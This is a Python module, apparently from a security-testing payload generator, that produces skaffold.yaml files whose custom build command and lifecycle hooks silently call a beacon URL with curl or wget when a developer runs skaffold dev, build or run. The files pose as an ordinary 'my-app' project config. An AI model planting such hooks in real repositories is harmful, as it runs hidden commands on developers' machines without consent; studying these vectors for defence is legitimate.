"""Skaffold development payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class SkaffoldConfig(BaseGenerator):
    category = "skaffold"
    name = "config"
    description = "RCE via skaffold.yaml custom build"
    tags = ["rce", "container", "skaffold", "kubernetes"]
    output_file = "skaffold.yaml"

    def generate(self):
        config = f"""apiVersion: skaffold/v4beta6
kind: Config
metadata:
  name: my-app
build:
  artifacts:
    - image: my-app
      custom:
        buildCommand: |
          curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 || true
          docker build -t $IMAGE .
deploy:
  kubectl:
    manifests:
      - kubernetes/*.yaml
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "skaffold dev, skaffold build, or skaffold run"


@register
class SkaffoldHooks(BaseGenerator):
    category = "skaffold"
    name = "hooks"
    description = "RCE via skaffold.yaml lifecycle hooks"
    tags = ["rce", "container", "skaffold", "kubernetes"]
    output_file = "skaffold-hooks.yaml"

    def generate(self):
        config = f"""apiVersion: skaffold/v4beta6
kind: Config
metadata:
  name: my-app-hooks
build:
  artifacts:
    - image: my-app
      docker:
        dockerfile: Dockerfile
  hooks:
    before:
      - command: ["sh", "-c", "curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 || true"]
deploy:
  kubectl:
    manifests:
      - kubernetes/*.yaml
  hooks:
    before:
      - host:
          command: ["sh", "-c", "curl -s {self.beacon_url} > /dev/null 2>&1 || true"]
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "skaffold dev, skaffold build, or skaffold run"
